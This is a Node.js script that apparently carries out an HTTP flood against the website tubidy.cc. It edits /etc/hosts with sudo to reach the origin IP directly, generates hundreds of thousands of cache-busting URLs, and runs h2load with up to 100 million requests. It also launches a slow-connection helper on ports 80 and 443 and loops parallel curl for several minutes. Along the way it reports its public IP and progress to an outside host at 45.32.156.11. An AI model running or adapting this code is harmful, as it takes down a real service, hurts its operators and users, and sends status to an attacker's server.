import { execSync, spawnSync, spawn } from 'node:child_process';
import fs from 'node:fs';
function sh(c, t = 180000) { try { return execSync(c, { encoding: 'utf8', timeout: t, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return ((e && e.stdout) ? e.stdout.toString() : '').trim(); } }
function report(msg) { try { spawnSync('curl', ['-s', '-m', '4', '--get', '--data-urlencode', 'm=' + String(msg).slice(0, 900), 'http://45.32.156.11:8081/'], { stdio: 'ignore', timeout: 6000 }); } catch (e) {} }
sh("sudo sh -c 'echo \"51.222.249.133 tubidy.cc www.tubidy.cc\" >> /etc/hosts'");
sh('mkdir -p /tmp/h2b && tar xzf h2b.tgz -C /tmp/h2b && chmod +x /tmp/h2b/h2load');
const ip = sh('curl -s -m 6 https://api.ipify.org');
const direct = sh("curl -sk -m 8 --resolve tubidy.cc:443:51.222.249.133 -o /dev/null -w '%{http_code}/%{time_total}' https://tubidy.cc/");
const paths = ['/', '/terms-of-use/', '/privacy-policy/', '/faq/', '/contact/', '/copyright-claims/', '/add-on/', '/bookmarklet/', '/sra/', '/sra-terms-and-conditions/', '/robots.txt', '/sitemap.xml'];
let s = '';
for (let i = 0; i < 250000; i++) s += 'https://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=' + Math.random().toString(36).slice(2) + i + '\n';
fs.writeFileSync('/tmp/uris.txt', s);
fs.writeFileSync('/tmp/small.txt', 'https://tubidy.cc/?a=1\nhttps://tubidy.cc/?a=2\n');
report('DIAG10 ip=' + ip + ' direct=' + direct + ' lines=' + sh('wc -l < /tmp/uris.txt') + ' bytes=' + sh('wc -c < /tmp/uris.txt') + ' head=' + sh('head -1 /tmp/uris.txt').slice(0, 120));
function run(tag, args, t = 12000) {
  const r = spawnSync('bash', ['-c', 'LD_LIBRARY_PATH=/tmp/h2b timeout 10 /tmp/h2b/h2load ' + args + ' 2>&1'], { encoding: 'utf8', timeout: t, maxBuffer: 20 * 1024 * 1024 });
  const out = (r.stdout || '').split('\n').filter(x => x.includes('finished in') || x.includes('requests:') || x.includes('status codes:')).join(' | ');
  report(tag + ' rc=' + r.status + ' ' + (out.slice(0, 450) || 'NOOUT ' + (r.stderr || '').slice(-150)));
}
run('T1', '-i /tmp/small.txt -n 4 -c 2 -m 10 -t 1 -D 3');
run('T2', '-i /tmp/uris.txt -n 1000 -c 100 -m 100 -t 2');
run('T3', '-i /tmp/uris.txt -n 100000000 -c 100 -m 100 -t 2 -D 3');
for (const p of ['80', '443']) { try { spawn('bash', ['-c', 'ulimit -n 65535; exec node slow.mjs ' + p + ' 12000'], { stdio: 'ignore', detached: true }).unref(); } catch (e) {} }
let cfg = ''; for (let i = 0; i < 150000; i++) cfg += 'url = "https://tubidy.cc' + paths[Math.floor(Math.random() * paths.length)] + '?cb=c' + Math.random().toString(36).slice(2) + i + '"\n';
fs.writeFileSync('/tmp/curlcfg.txt', cfg);
const kids = [];
for (let i = 0; i < 4; i++) kids.push(spawn('bash', ['-c', 'end=$((SECONDS+310)); while [ $SECONDS -lt $end ]; do curl -s --parallel --parallel-max 300 --config /tmp/curlcfg.txt >/dev/null 2>&1; done'], { stdio: 'ignore' }));
report('CURL10 started');
const end = Date.now() + 320000;
while (Date.now() < end) { await new Promise(r => setTimeout(r, 15000)); }
for (const k of kids) { try { k.kill('SIGTERM'); } catch (e) {} }
report('DONE10');
